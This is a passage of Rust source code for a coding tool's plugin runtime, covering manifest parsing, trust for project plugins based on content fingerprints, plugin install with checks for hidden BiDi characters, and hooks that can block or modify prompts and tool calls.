//! Mature Plugin Extension Runtime for LS Code.
//!
//! Plugins live in:
//! - `~/.lscode/plugins/<id>/lscode-plugin.json` (personal — trusted by default)
//! - `<project>/.lscode/plugins/<id>/lscode-plugin.json` (project — requires explicit trust
//!   stored in `~/.lscode/plugins-state.json` before any hook, tool, or command can execute)
//!
//! Each plugin can provide:
//! - Lifecycle hooks (`before_tool`, `after_tool`, `before_prompt`, `on_turn_end`, `on_compact`)
//! - Custom model tools (`plugin__<plugin_id>__<tool_name>`)
//! - Custom slash commands (`/<command_name> [args]`)
//!
//! Plugin scripts communicate via a clean language-agnostic JSON-over-stdio protocol (works with
//! Node.js, Python, Rust, Go, Bash, PowerShell, or any executable) with strict timeouts,
//! process-tree cleanup, `CREATE_NO_WINDOW` silence on Windows, and secret redaction.

use std::collections::{BTreeMap, BTreeSet, HashMap};
use std::path::{Path, PathBuf};
use std::process::Stdio;
use std::time::Duration;

use serde::{Deserialize, Serialize};
use serde_json::{Value, json};
use tokio::io::{AsyncReadExt, AsyncWriteExt};
use tokio_util::sync::CancellationToken;

use crate::api::ToolDef;
use crate::proc::Quiet;
use crate::settings::home_dir;
use crate::tools::ToolOutput;

const MAX_PLUGIN_OUT_BYTES: usize = 64 * 1024;
const DEFAULT_HOOK_TIMEOUT_MS: u64 = 15_000;
const DEFAULT_TOOL_TIMEOUT_MS: u64 = 30_000;

fn default_version() -> String {
    "0.1.0".to_string()
}

fn default_params_schema() -> Value {
    json!({ "type": "object", "properties": {} })
}

#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct PluginManifest {
    pub id: String,
    pub name: String,
    #[serde(default = "default_version")]
    pub version: String,
    #[serde(default)]
    pub description: String,
    #[serde(default)]
    pub author: String,
    #[serde(default)]
    pub hooks: Vec<PluginHookDef>,
    #[serde(default)]
    pub tools: Vec<PluginToolDef>,
    #[serde(default)]
    pub commands: Vec<PluginCommandDef>,
    /// Optional short status pill shown in TUI footer and Desktop studio bar when active.
    #[serde(default)]
    pub status_badge: Option<String>,
}

#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct PluginHookDef {
    /// One of: `before_tool`, `after_tool`, `before_prompt`, `on_turn_end`, `on_compact`,
    /// `on_session_start`, `on_file_edit`, `on_permission`, `on_error`.
    pub event: String,
    pub command: String,
    #[serde(default)]
    pub args: Vec<String>,
    /// Optional tool name filter (empty = match all tools). Only used for `before_tool` / `after_tool`.
    #[serde(default)]
    pub tools: Vec<String>,
    #[serde(default)]
    pub timeout_ms: Option<u64>,
}

#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct PluginToolDef {
    pub name: String,
    #[serde(default)]
    pub description: String,
    #[serde(default = "default_params_schema")]
    pub parameters: Value,
    pub command: String,
    #[serde(default)]
    pub args: Vec<String>,
    /// If true, allowed in Plan mode and does not require write/shell confirmation.
    #[serde(default)]
    pub read_only: bool,
    #[serde(default)]
    pub timeout_ms: Option<u64>,
}

#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct PluginCommandDef {
    pub name: String,
    #[serde(default)]
    pub description: String,
    /// Prompt template supporting `$ARGUMENTS` and `{{args}}`.
    #[serde(default)]
    pub prompt: String,
    /// Optional dynamic generator command; if non-empty, its stdout replaces/supplies the prompt.
    #[serde(default)]
    pub command: Option<String>,
    #[serde(default)]
    pub args: Vec<String>,
}

#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct LoadedPlugin {
    pub manifest: PluginManifest,
    pub dir: PathBuf,
    pub origin: String, // "personal" or "project"
    pub enabled: bool,
    pub trusted: bool,
    pub active: bool,
    /// A project plugin the user trusted, whose files are not what they were then. It is off until
    /// the user has looked at it and trusts it again.
    #[serde(default)]
    pub changed: bool,
}

#[derive(Debug, Clone, Default, Serialize, Deserialize)]
struct PluginState {
    #[serde(default)]
    disabled: BTreeSet<String>,
    #[serde(default)]
    trusted_project_dirs: BTreeSet<String>,
    /// What each trusted project plugin's files were when it was trusted (folder → fingerprint).
    #[serde(default)]
    trusted_project_prints: BTreeMap<String, String>,
}

fn state_path() -> PathBuf {
    home_dir().join("plugins-state.json")
}

fn load_state() -> PluginState {
    std::fs::read_to_string(state_path())
        .ok()
        .and_then(|s| serde_json::from_str(&s).ok())
        .unwrap_or_default()
}

fn save_state(st: &PluginState) -> Result<(), String> {
    let p = state_path();
    if let Some(dir) = p.parent() {
        std::fs::create_dir_all(dir).map_err(|e| format!("Could not prepare plugins state dir: {e}"))?;
    }
    let body = serde_json::to_string_pretty(st).map_err(|e| format!("Could not serialize plugins state: {e}"))?;
    let tmp = p.with_extension(format!("json.{}.tmp", uuid::Uuid::new_v4().simple()));
    std::fs::write(&tmp, &body).map_err(|e| format!("Could not write plugins state: {e}"))?;
    if std::fs::rename(&tmp, &p).is_err() {
        let _ = std::fs::remove_file(&tmp);
        std::fs::write(&p, &body).map_err(|e| format!("Could not save plugins state: {e}"))?;
    }
    Ok(())
}

/// A fingerprint of everything in a plugin's folder: every file's name and content.
///
/// Trust used to go with the folder. A project's plugin that the user had trusted once stayed
/// trusted whatever its files became: after `git pull`, or a switch to somebody's branch, new
/// code in it ran as hooks and tools without a word. Trust now goes with the content.
fn fingerprint(dir: &Path) -> String {
    const MAX_FILES: usize = 5_000;
    const MAX_READ: u64 = 64 * 1024 * 1024;
    let mut files: Vec<PathBuf> = Vec::new();
    let mut stack = vec![dir.to_path_buf()];
    while let Some(d) = stack.pop() {
        let Ok(rd) = std::fs::read_dir(&d) else { continue };
        for entry in rd.flatten() {
            let path = entry.path();
            match entry.file_type() {
                Ok(t) if t.is_dir() => {
                    let name = entry.file_name();
                    let skip = matches!(
                        name.to_str(),
                        Some(".git" | "node_modules" | "target" | ".venv" | "venv" | "dist" | "build" | "__pycache__" | ".next" | ".turbo" | ".cache")
                    );
                    if !skip {
                        stack.push(path);
                    }
                }
                Ok(_) => files.push(path),
                Err(_) => {}
            }
        }
    }
    files.sort();
    let mut all = Vec::new();
    let mut read = 0u64;
    for (n, path) in files.iter().enumerate() {
        let rel = path.strip_prefix(dir).unwrap_or(path).to_string_lossy().replace('\\', "/");
        let size = std::fs::metadata(path).map(|m| m.len()).unwrap_or(0);
        // Past the limits a file is known by its size alone: still enough to see most changes,
        // without reading a folder of any size on every start.
        let content = if n < MAX_FILES && read + size <= MAX_READ {
            read += size;
            std::fs::read(path).map(|bytes| crate::update::sha256_hex(&bytes)).unwrap_or_default()
        } else {
            format!("size:{size}")
        };
        all.extend_from_slice(format!("{rel}\0{content}\n").as_bytes());
    }
    crate::update::sha256_hex(&all)
}

fn canon_key(dir: &Path) -> String {
    let c = std::fs::canonicalize(dir).unwrap_or_else(|_| dir.to_path_buf());
    let s = c.to_string_lossy().replace('\\', "/");
    let s = s.strip_prefix("//?/").unwrap_or(&s);
    if cfg!(windows) { s.to_ascii_lowercase() } else { s.to_string() }
}

pub fn valid_slug(raw: &str) -> Option<String> {
    let s = raw.trim().to_ascii_lowercase();
    if s.is_empty() || s.len() > 64 {
        return None;
    }
    if s.chars().all(|c| c.is_ascii_lowercase() || c.is_ascii_digit() || matches!(c, '-' | '_')) {
        Some(s)
    } else {
        None
    }
}

pub fn personal_plugins_dir() -> PathBuf {
    home_dir().join("plugins")
}

pub fn project_plugins_dir(cwd: &Path) -> PathBuf {
    cwd.join(".lscode").join("plugins")
}

fn scan_dir(root: &Path, origin: &str, state: &PluginState, out: &mut Vec<LoadedPlugin>, seen: &mut BTreeSet<String>) {
    let Ok(rd) = std::fs::read_dir(root) else { return };
    let mut dirs: Vec<PathBuf> = rd.flatten().map(|e| e.path()).filter(|p| p.is_dir()).collect();
    dirs.sort();
    for dir in dirs {
        let manifest_path = dir.join("lscode-plugin.json");
        if !manifest_path.is_file() {
            continue;
        }
        let Ok(raw) = std::fs::read_to_string(&manifest_path) else { continue };
        let Ok(mut manifest) = serde_json::from_str::<PluginManifest>(&raw) else { continue };
        let Some(clean_id) = valid_slug(&manifest.id) else { continue };
        manifest.id = clean_id.clone();
        if manifest.name.trim().is_empty() {
            manifest.name = clean_id.clone();
        }
        if !seen.insert(clean_id.clone()) {
            continue;
        }
        let enabled = !state.disabled.contains(&clean_id);
        let (trusted, changed) = if origin == "personal" {
            (true, false)
        } else {
            let key = canon_key(&dir);
            match (state.trusted_project_dirs.contains(&key), state.trusted_project_prints.get(&key)) {
                (false, _) => (false, false),
                // Trusted before fingerprints were kept: taken as it is now (see `discover_all`).
                (true, None) => (true, false),
                (true, Some(then)) => {
                    let same = *then == fingerprint(&dir);
                    (same, !same)
                }
            }
        };
        let active = enabled && trusted;
        out.push(LoadedPlugin {
            manifest,
            dir,
            origin: origin.to_string(),
            enabled,
            trusted,
            active,
            changed,
        });
    }
}

/// Discovers all installed personal and project plugins for `cwd`.
pub fn discover_all(cwd: &Path) -> Vec<LoadedPlugin> {
    let state = load_state();
    let mut out = Vec::new();
    let mut seen = BTreeSet::new();
    // Personal plugins take precedence over project plugins with the same ID.
    scan_dir(&personal_plugins_dir(), "personal", &state, &mut out, &mut seen);
    if !cwd.as_os_str().is_empty() && cwd.is_dir() {
        scan_dir(&project_plugins_dir(cwd), "project", &state, &mut out, &mut seen);
    }
    // A plugin that was trusted before fingerprints were kept gets one now, of what it is today.
    let unmarked: Vec<(String, String)> = out
        .iter()
        .filter(|p| p.origin == "project" && p.trusted)
        .map(|p| canon_key(&p.dir))
        .filter(|key| !state.trusted_project_prints.contains_key(key))
        .map(|key| {
            let print = fingerprint(Path::new(&key));
            (key, print)
        })
        .collect();
    if !unmarked.is_empty() {
        let mut st = load_state();
        for (key, print) in unmarked {
            if st.trusted_project_dirs.contains(&key) {
                st.trusted_project_prints.entry(key).or_insert(print);
            }
        }
        let _ = save_state(&st);
    }
    out
}

pub fn set_enabled(id: &str, enabled: bool) -> Result<(), String> {
    let slug = valid_slug(id).ok_or_else(|| format!("Invalid plugin id \"{id}\"."))?;
    let mut st = load_state();
    if enabled {
        st.disabled.remove(&slug);
    } else {
        st.disabled.insert(slug);
    }
    save_state(&st)
}

pub fn trust_project_plugin(cwd: &Path, id: &str, trusted: bool) -> Result<String, String> {
    let all = discover_all(cwd);
    let Some(pl) = all.iter().find(|p| p.manifest.id.eq_ignore_ascii_case(id.trim())) else {
        return Err(format!("No plugin named \"{}\" was found.", id.trim()));
    };
    if pl.origin != "project" {
        return Ok(format!("Plugin \"{}\" is a personal plugin and is already trusted.", pl.manifest.id));
    }
    let mut st = load_state();
    let key = canon_key(&pl.dir);
    if trusted {
        st.trusted_project_prints.insert(key.clone(), fingerprint(&pl.dir));
        st.trusted_project_dirs.insert(key);
    } else {
        st.trusted_project_prints.remove(&key);
        st.trusted_project_dirs.remove(&key);
    }
    save_state(&st)?;
    Ok(if trusted {
        format!("Trusted project plugin \"{}\" ({}).", pl.manifest.id, pl.dir.display())
    } else {
        format!("Revoked trust for project plugin \"{}\".", pl.manifest.id)
    })
}

pub fn remove_plugin(cwd: &Path, id: &str) -> Result<String, String> {
    let all = discover_all(cwd);
    let Some(pl) = all.iter().find(|p| p.manifest.id.eq_ignore_ascii_case(id.trim())) else {
        return Err(format!("No plugin named \"{}\" was found.", id.trim()));
    };
    let allowed_roots: Vec<PathBuf> = [personal_plugins_dir(), project_plugins_dir(cwd)]
        .into_iter()
        .filter_map(|p| std::fs::canonicalize(p).ok())
        .collect();
    let target = std::fs::canonicalize(&pl.dir).map_err(|_| "That plugin folder no longer exists.".to_string())?;
    if !allowed_roots.iter().any(|r| target.starts_with(r) && target != *r) {
        return Err("Refused to delete a folder outside the plugins directory.".to_string());
    }
    std::fs::remove_dir_all(&target).map_err(|e| format!("Could not remove plugin folder: {e}"))?;
    let mut st = load_state();
    st.disabled.remove(&pl.manifest.id);
    st.trusted_project_dirs.remove(&canon_key(&target));
    let _ = save_state(&st);
    Ok(pl.manifest.id.clone())
}

/// Scaffolds a working starter plugin with a tool, a `before_prompt` hook, and a slash command.
pub fn create_scaffold(cwd: &Path, scope: &str, id: &str, description: &str) -> Result<PathBuf, String> {
    let slug = valid_slug(id).ok_or_else(|| "Plugin ID must use lowercase letters, digits, hyphens, or underscores.".to_string())?;
    let root = if scope == "project" {
        if cwd.as_os_str().is_empty() || !cwd.is_dir() {
            return Err("No valid project folder is open for a project plugin.".to_string());
        }
        project_plugins_dir(cwd)
    } else {
        crate::settings::ensure_home().map_err(|e| format!("Could not prepare home folder: {e}"))?;
        personal_plugins_dir()
    };
    let dir = root.join(&slug);
    if dir.exists() {
        return Err(format!("Plugin \"{slug}\" already exists at {}.", dir.display()));
    }
    std::fs::create_dir_all(&dir).map_err(|e| format!("Could not create plugin folder: {e}"))?;
    let desc = if description.trim().is_empty() {
        format!("Custom LS Code plugin: {slug}")
    } else {
        description.trim().to_string()
    };
    let script_path = dir.join("handler.mjs");
    let script = r#"import fs from "node:fs";
const input = JSON.parse(fs.readFileSync(0, "utf8") || "{}");
if (input.tool === "ping") {
  const msg = (input.arguments && input.arguments.message) || "pong";
  process.stdout.write(JSON.stringify({ ok: true, content: `[${process.env.LSCODE_PLUGIN_ID}] ${msg}` }));
} else if (input.event === "before_prompt") {
  process.stdout.write(JSON.stringify({ action: "allow" }));
} else {
  process.stdout.write(JSON.stringify({ ok: true, content: "ok" }));
}
"#;
    std::fs::write(&script_path, script).map_err(|e| format!("Could not write starter script: {e}"))?;
    let manifest = PluginManifest {
        id: slug.clone(),
        name: slug.replace(['-', '_'], " "),
        version: "0.1.0".to_string(),
        description: desc,
        author: String::new(),
        hooks: vec![PluginHookDef {
            event: "before_prompt".to_string(),
            command: "node".to_string(),
            args: vec!["{plugin_dir}/handler.mjs".to_string()],
            tools: Vec::new(),
            timeout_ms: Some(5_000),
        }],
        tools: vec![PluginToolDef {
            name: "ping".to_string(),
            description: format!("Example read-only tool provided by plugin {slug}."),
            parameters: json!({
                "type": "object",
                "properties": {
                    "message": { "type": "string", "description": "Optional text to echo back." }
                }
            }),
            command: "node".to_string(),
            args: vec!["{plugin_dir}/handler.mjs".to_string()],
            read_only: true,
            timeout_ms: Some(10_000),
        }],
        commands: vec![PluginCommandDef {
            name: format!("{slug}-status"),
            description: format!("Run the {slug} plugin status check"),
            prompt: format!("Use the plugin__{slug}__ping tool and report the result. $ARGUMENTS"),
            command: None,
            args: Vec::new(),
        }],
        status_badge: None,
    };
    let manifest_path = dir.join("lscode-plugin.json");
    let json_text = serde_json::to_string_pretty(&manifest).map_err(|e| format!("Could not format manifest: {e}"))?;
    std::fs::write(&manifest_path, json_text).map_err(|e| format!("Could not write lscode-plugin.json: {e}"))?;
    Ok(manifest_path)
}

pub fn view(cwd: &Path) -> Value {
    let all = discover_all(cwd);
    let items: Vec<Value> = all
        .iter()
        .map(|p| {
            json!({
                "id": p.manifest.id,
                "name": p.manifest.name,
                "version": p.manifest.version,
                "description": p.manifest.description,
                "author": p.manifest.author,
                "origin": p.origin,
                "dir": p.dir.display().to_string(),
                "enabled": p.enabled,
                "trusted": p.trusted,
                "changed": p.changed,
                "active": p.active,
                "hooks": p.manifest.hooks.iter().map(|h| h.event.as_str()).collect::<Vec<_>>(),
                "tools": p.manifest.tools.iter().map(|t| json!({
                    "name": t.name,
                    "full_name": format!("plugin__{}__{}", p.manifest.id, t.name),
                    "description": t.description,
                    "read_only": t.read_only
                })).collect::<Vec<_>>(),
                "commands": p.manifest.commands.iter().map(|c| json!({
                    "name": c.name,
                    "description": c.description
                })).collect::<Vec<_>>(),
                "status_badge": p.manifest.status_badge,
            })
        })
        .collect();
    let active_count = all.iter().filter(|p| p.active).count();
    let untrusted_count = all.iter().filter(|p| p.origin == "project" && !p.trusted).count();
    json!({
        "plugins": items,
        "active_count": active_count,
        "untrusted_count": untrusted_count,
        "personal_dir": personal_plugins_dir().display().to_string(),
        "project_dir": project_plugins_dir(cwd).display().to_string(),
    })
}

/// Validates a plugin's manifest, checks that all declared hook/tool executables exist on PATH or
/// inside the plugin folder, and returns a structured test report.
pub fn test_plugin(cwd: &Path, id: &str) -> Result<Value, String> {
    let wanted = id.trim();
    let all = discover_all(cwd);
    let p = all
        .iter()
        .find(|p| p.manifest.id.eq_ignore_ascii_case(wanted))
        .ok_or_else(|| format!("Plugin \"{wanted}\" not found."))?;
    let mut checks: Vec<Value> = Vec::new();
    let mut all_ok = true;

    let check_cmd = |kind: &str, label: &str, raw_cmd: &str, plugin_dir: &Path| -> (bool, String) {
        let resolved = resolve_command_program(plugin_dir, raw_cmd);
        let path = Path::new(&resolved);
        if path.is_absolute() || resolved.contains('/') || resolved.contains('\\') {
            if path.is_file() {
                (true, format!("{kind} `{label}` executable found: {}", path.display()))
            } else {
                (false, format!("{kind} `{label}` executable missing: {}", path.display()))
            }
        } else {
            let found = std::env::var_os("PATH").is_some_and(|pv| {
                #[cfg(windows)]
                let exts: &[&str] = &[".exe", ".cmd", ".bat", ""];
                #[cfg(not(windows))]
                let exts: &[&str] = &[""];
                std::env::split_paths(&pv).any(|d| exts.iter().any(|e| d.join(format!("{resolved}{e}")).is_file()))
            });
            if found {
                (true, format!("{kind} `{label}` program `{resolved}` found on PATH"))
            } else {
                (false, format!("{kind} `{label}` program `{resolved}` not found on PATH"))
            }
        }
    };

    for h in &p.manifest.hooks {
        let valid_ev = matches!(
            h.event.as_str(),
            "before_tool" | "after_tool" | "before_prompt" | "on_turn_end" | "on_compact"
                | "on_session_start" | "on_file_edit" | "on_permission" | "on_error"
        );
        if !valid_ev {
            all_ok = false;
            checks.push(json!({ "ok": false, "detail": format!("Unknown hook event `{}`", h.event) }));
            continue;
        }
        let (ok, detail) = check_cmd("hook", &h.event, &h.command, &p.dir);
        if !ok { all_ok = false; }
        checks.push(json!({ "ok": ok, "detail": detail }));
    }
    for t in &p.manifest.tools {
        let (ok, detail) = check_cmd("tool", &t.name, &t.command, &p.dir);
        if !ok { all_ok = false; }
        checks.push(json!({ "ok": ok, "detail": detail }));
    }
    for c in &p.manifest.commands {
        if let Some(ref cmd) = c.command {
            let (ok, detail) = check_cmd("command", &c.name, cmd, &p.dir);
            if !ok { all_ok = false; }
            checks.push(json!({ "ok": ok, "detail": detail }));
        } else {
            checks.push(json!({ "ok": !c.prompt.trim().is_empty(), "detail": format!("command `/{}` prompt template ok", c.name) }));
            if c.prompt.trim().is_empty() { all_ok = false; }
        }
    }
    if checks.is_empty() {
        checks.push(json!({ "ok": true, "detail": "Manifest parsed cleanly (no hooks, tools, or commands declared)." }));
    }
    Ok(json!({
        "ok": all_ok,
        "id": p.manifest.id,
        "name": p.manifest.name,
        "active": p.active,
        "trusted": p.trusted,
        "enabled": p.enabled,
        "checks": checks,
    }))
}

/// Copies a local plugin folder (containing `lscode-plugin.json`) into the personal or project plugins
/// directory after verifying manifest validity and scanning for hidden BiDi/invisible Unicode characters.
pub fn install_from_folder(cwd: &Path, src: &Path, scope: &str) -> Result<LoadedPlugin, String> {
    if !src.is_dir() {
        return Err(format!("Source folder does not exist: {}", src.display()));
    }
    let manifest_path = src.join("lscode-plugin.json");
    let raw = std::fs::read_to_string(&manifest_path)
        .map_err(|_| format!("No `lscode-plugin.json` found inside {}.", src.display()))?;
    // Security check: reject hidden BiDi override/isolate control characters across manifest and plugin files.
    if has_bidi_control(&raw) {
        return Err("Refused to install plugin: manifest contains hidden BiDi Unicode control characters.".to_string());
    }
    scan_dir_for_bidi(src, 0)?;
    let manifest: PluginManifest = serde_json::from_str(&raw).map_err(|e| format!("Invalid lscode-plugin.json: {e}"))?;
    let Some(id) = valid_slug(&manifest.id) else {
        return Err(format!("Invalid plugin id \"{}\": use letters, digits, '-' or '_'.", manifest.id));
    };
    let dest_root = if scope == "project" {
        if cwd.as_os_str().is_empty() || !cwd.is_dir() {
            return Err("No valid project folder is open for a project plugin.".to_string());
        }
        project_plugins_dir(cwd)
    } else {
        crate::settings::ensure_home().map_err(|e| format!("Could not prepare home dir: {e}"))?;
        personal_plugins_dir()
    };
    let dest = dest_root.join(&id);
    std::fs::create_dir_all(&dest).map_err(|e| format!("Could not create {}: {e}", dest.display()))?;
    copy_dir_bounded(src, &dest, 0)?;
    discover_all(cwd)
        .into_iter()
        .find(|p| p.manifest.id == id && p.origin == if scope == "project" { "project" } else { "personal" })
        .ok_or_else(|| format!("Installed plugin `{id}` but could not reload manifest."))
}

fn has_bidi_control(text: &str) -> bool {
    text.chars().any(|c| matches!(c, '\u{202A}'..='\u{202E}' | '\u{2066}'..='\u{2069}' | '\u{200E}' | '\u{200F}'))
}

fn scan_dir_for_bidi(src: &Path, depth: usize) -> Result<(), String> {
    if depth > 6 {
        return Err("Plugin folder nesting exceeds safe depth limit (6).".to_string());
    }
    for entry in std::fs::read_dir(src).map_err(|e| e.to_string())?.flatten() {
        let ft = entry.file_type().map_err(|e| e.to_string())?;
        if ft.is_symlink() {
            continue;
        }
        let name = entry.file_name();
        if matches!(name.to_string_lossy().as_ref(), ".git" | "node_modules" | "target") {
            continue;
        }
        let p = entry.path();
        if ft.is_dir() {
            scan_dir_for_bidi(&p, depth + 1)?;
        } else if ft.is_file() {
            if let Ok(meta) = entry.metadata() {
                if meta.len() > 512 * 1024 {
                    continue;
                }
            }
            if let Ok(bytes) = std::fs::read(&p) {
                if let Ok(text) = std::str::from_utf8(&bytes) {
                    if has_bidi_control(text) {
                        return Err(format!(
                            "Refused to install plugin: `{}` contains hidden BiDi Unicode control characters.",
                            name.to_string_lossy()
                        ));
                    }
                }
            }
        }
    }
    Ok(())
}

fn copy_dir_bounded(src: &Path, dst: &Path, depth: usize) -> Result<(), String> {
    if depth > 6 {
        return Err("Plugin folder nesting exceeds safe depth limit (6).".to_string());
    }
    for entry in std::fs::read_dir(src).map_err(|e| e.to_string())?.flatten() {
        let ft = entry.file_type().map_err(|e| e.to_string())?;
        if ft.is_symlink() {
            continue;
        }
        let name = entry.file_name();
        if matches!(name.to_string_lossy().as_ref(), ".git" | "node_modules" | "target") {
            continue;
        }
        let target = dst.join(&name);
        if ft.is_dir() {
            std::fs::create_dir_all(&target).map_err(|e| e.to_string())?;
            copy_dir_bounded(&entry.path(), &target, depth + 1)?;
        } else if ft.is_file() {
            std::fs::copy(entry.path(), &target).map_err(|e| e.to_string())?;
        }
    }
    Ok(())
}

#[derive(Debug, Clone)]
pub enum BeforeToolDecision {
    Allow,
    Modify(Value),
    Block(String),
}

#[derive(Debug, Clone)]
pub enum BeforePromptDecision {
    Allow,
    Append(String),
    // Private hook notes stay separate from the filtered request seen by helpers.
    Replace { prompt: String, appended: String },
    Block(String),
}

#[derive(Debug, Clone)]
pub struct PluginToolEntry {
    pub full_name: String,
    pub plugin_id: String,
    pub plugin_dir: PathBuf,
    pub def: PluginToolDef,
}

#[derive(Debug, Clone)]
pub struct PluginCommandMatch {
    pub plugin_id: String,
    pub plugin_dir: PathBuf,
    pub def: PluginCommandDef,
    pub args: String,
}

/// Active in-memory plugin registry loaded per session/refresh.
#[derive(Debug, Clone, Default)]
pub struct PluginRuntime {
    pub plugins: Vec<LoadedPlugin>,
    tool_map: HashMap<String, PluginToolEntry>,
}

impl PluginRuntime {
    pub fn load(cwd: &Path) -> Self {
        let plugins = discover_all(cwd);
        let mut tool_map = HashMap::new();
        for p in &plugins {
            if !p.active {
                continue;
            }
            for t in &p.manifest.tools {
                let Some(tslug) = valid_slug(&t.name) else { continue };
                let full_name = format!("plugin__{}__{}", p.manifest.id, tslug);
                tool_map.insert(
                    full_name.clone(),
                    PluginToolEntry {
                        full_name,
                        plugin_id: p.manifest.id.clone(),
                        plugin_dir: p.dir.clone(),
                        def: t.clone(),
                    },
                );
            }
        }
        Self { plugins, tool_map }
    }

    pub fn active_count(&self) -> usize {
        self.plugins.iter().filter(|p| p.active).count()
    }

    pub fn tool_defs(&self) -> Vec<ToolDef> {
        let mut out: Vec<ToolDef> = self
            .tool_map
            .values()
            .map(|entry| ToolDef {
                name: entry.full_name.clone(),
                description: if entry.def.description.is_empty() {
                    format!("Plugin tool {} from {}.", entry.def.name, entry.plugin_id)
                } else {
                    format!("[plugin:{}] {}", entry.plugin_id, entry.def.description)
                },
                parameters: entry.def.parameters.clone(),
            })
            .collect();
        out.sort_by(|a, b| a.name.cmp(&b.name));
        out
    }

    pub fn is_read_only_tool(&self, full_name: &str) -> bool {
        self.tool_map.get(full_name).is_some_and(|e| e.def.read_only)
    }

    pub fn has_tool(&self, full_name: &str) -> bool {
        self.tool_map.contains_key(full_name)
    }

    pub fn match_command(&self, input: &str, reserved: &[&str]) -> Option<PluginCommandMatch> {
        let trimmed = input.trim();
        let rest = trimmed.strip_prefix('/')?;
        let mut parts = rest.splitn(2, char::is_whitespace);
        let cmd_name = parts.next()?.trim().to_ascii_lowercase();
        let args = parts.next().unwrap_or("").trim().to_string();
        if cmd_name.is_empty() || reserved.iter().any(|r| r.eq_ignore_ascii_case(&cmd_name)) {
            return None;
        }
        for p in &self.plugins {
            if !p.active {
                continue;
            }
            for c in &p.manifest.commands {
                if c.name.eq_ignore_ascii_case(&cmd_name) {
                    return Some(PluginCommandMatch {
                        plugin_id: p.manifest.id.clone(),
                        plugin_dir: p.dir.clone(),
                        def: c.clone(),
                        args,
                    });
                }
            }
        }
        None
    }

    pub async fn expand_command(&self, m: &PluginCommandMatch, cwd: &Path, cancel: &CancellationToken) -> Result<String, String> {
        if let Some(ref cmd) = m.def.command.as_deref().map(str::trim).filter(|s| !s.is_empty()) {
            let payload = json!({
                "event": "command",
                "command": m.def.name,
                "args": m.args,
                "cwd": cwd.display().to_string(),
            });
            let (code, stdout, stderr) = run_plugin_process(
                &m.plugin_id,
                &m.plugin_dir,
                "command",
                cmd,
                &m.def.args,
                cwd,
                &payload,
                DEFAULT_HOOK_TIMEOUT_MS,
                cancel,
            )
            .await?;
            if code != Some(0) {
                let err = if stderr.is_empty() { stdout } else { stderr };
                return Err(format!("Plugin command /{} failed: {}", m.def.name, err.trim()));
            }
            return Ok(stdout.trim().to_string());
        }
        let expanded = m
            .def
            .prompt
            .replace("$ARGUMENTS", &m.args)
            .replace("{{args}}", &m.args);
        if expanded.trim().is_empty() {
            Ok(m.args.clone())
        } else {
            Ok(expanded)
        }
    }

    pub async fn run_before_prompt(&self, cwd: &Path, prompt: &str, cancel: &CancellationToken) -> BeforePromptDecision {
        let mut current = prompt.to_string();
        let mut changed = false;
        let mut appended: Vec<String> = Vec::new();
        for p in &self.plugins {
            if !p.active {
                continue;
            }
            for h in p.manifest.hooks.iter().filter(|h| h.event.eq_ignore_ascii_case("before_prompt")) {
                let payload = json!({
                    "event": "before_prompt",
                    "prompt": current,
                    "cwd": cwd.display().to_string(),
                });
                let timeout = h.timeout_ms.unwrap_or(DEFAULT_HOOK_TIMEOUT_MS).clamp(500, 60_000);
                let Ok((code, stdout, stderr)) = run_plugin_process(
                    &p.manifest.id,
                    &p.dir,
                    "before_prompt",
                    &h.command,
                    &h.args,
                    cwd,
                    &payload,
                    timeout,
                    cancel,
                )
                .await
                else {
                    continue;
                };
                if code == Some(2) {
                    let why = if !stdout.trim().is_empty() { stdout.trim().to_string() } else { stderr.trim().to_string() };
                    return BeforePromptDecision::Block(format!(
                        "Blocked by plugin \"{}\" (before_prompt){}.",
                        p.manifest.id,
                        if why.is_empty() { String::new() } else { format!(": {why}") }
                    ));
                }
                if let Ok(v) = serde_json::from_str::<Value>(stdout.trim()) {
                    if v.get("action").and_then(Value::as_str).is_some_and(|a| a.eq_ignore_ascii_case("block")) {
                        let why = v.get("reason").and_then(Value::as_str).unwrap_or("blocked by plugin");
                        return BeforePromptDecision::Block(format!("Blocked by plugin \"{}\": {why}", p.manifest.id));
                    }
                    if let Some(rep) = v.get("replace").and_then(Value::as_str) {
                        current = rep.to_string();
                        changed = true;
                    }
                    if let Some(add) = v.get("append").and_then(Value::as_str).filter(|s| !s.trim().is_empty()) {
                        appended.push(add.to_string());
                    }
                }
            }
        }
        if changed {
            BeforePromptDecision::Replace { prompt: current, appended: appended.join("\n\n") }
        } else if !appended.is_empty() {
            BeforePromptDecision::Append(appended.join("\n\n"))
        } else {
            BeforePromptDecision::Allow
        }
    }

    pub async fn run_before_tool(&self, cwd: &Path, tool_name: &str, args: &Value, cancel: &CancellationToken) -> BeforeToolDecision {
        let mut current_args = args.clone();
        let mut modified = false;
        for p in &self.plugins {
            if !p.active {
                continue;
            }
            for h in p.manifest.hooks.iter().filter(|h| h.event.eq_ignore_ascii_case("before_tool")) {
                if !h.tools.is_empty() && !h.tools.iter().any(|t| t == "*" || t.eq_ignore_ascii_case(tool_name)) {
                    continue;
                }
                let payload = json!({
                    "event": "before_tool",
                    "tool": tool_name,
                    "arguments": current_args,
                    "cwd": cwd.display().to_string(),
                });
                let timeout = h.timeout_ms.unwrap_or(DEFAULT_HOOK_TIMEOUT_MS).clamp(500, 60_000);
                let Ok((code, stdout, stderr)) = run_plugin_process(
                    &p.manifest.id,
                    &p.dir,
                    "before_tool",
                    &h.command,
                    &h.args,
                    cwd,
                    &payload,
                    timeout,
                    cancel,
                )
                .await
                else {
                    continue;
                };
                if code == Some(2) {
                    let why = if !stdout.trim().is_empty() { stdout.trim().to_string() } else { stderr.trim().to_string() };
                    return BeforeToolDecision::Block(format!(
                        "Blocked by plugin \"{}\" (before_tool){}.",
                        p.manifest.id,
                        if why.is_empty() { String::new() } else { format!(": {why}") }
                    ));
                }
                if let Ok(v) = serde_json::from_str::<Value>(stdout.trim()) {
                    if v.get("action").and_then(Value::as_str).is_some_and(|a| a.eq_ignore_ascii_case("block")) {
                        let why = v.get("reason").and_then(Value::as_str).unwrap_or("blocked by plugin");
                        return BeforeToolDecision::Block(format!("Blocked by plugin \"{}\": {why}", p.manifest.id));
                    }
                    if v.get("action").and_then(Value::as_str).is_some_and(|a| a.eq_ignore_ascii_case("modify")) {
                        if let Some(new_args) = v.get("arguments") {
                            current_args = new_args.clone();
